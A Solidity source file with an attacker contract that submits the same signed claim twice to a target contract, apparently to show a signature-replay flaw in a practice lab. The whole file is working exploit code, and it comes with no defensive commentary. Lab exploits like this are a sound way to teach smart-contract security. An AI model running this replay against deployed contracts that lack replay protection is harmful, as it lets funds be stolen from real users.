// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

interface ISignatureReplayTarget {
    function claim(uint256 amount, bytes calldata signature) external;
}

/// @notice Calls the vulnerable claim twice from the same address. The
/// signature must be issued for this attack contract, amount, and target.
contract SignatureReplayAttacker {
    function replay(address target, uint256 amount, bytes calldata signature)
        external
        returns (bool firstClaimSucceeded, bool replaySucceeded)
    {
        ISignatureReplayTarget lab = ISignatureReplayTarget(target);
        lab.claim(amount, signature);
        firstClaimSucceeded = true;

        try lab.claim(amount, signature) {
            replaySucceeded = true;
        } catch {
            replaySucceeded = false;
        }
    }

    receive() external payable {}
}
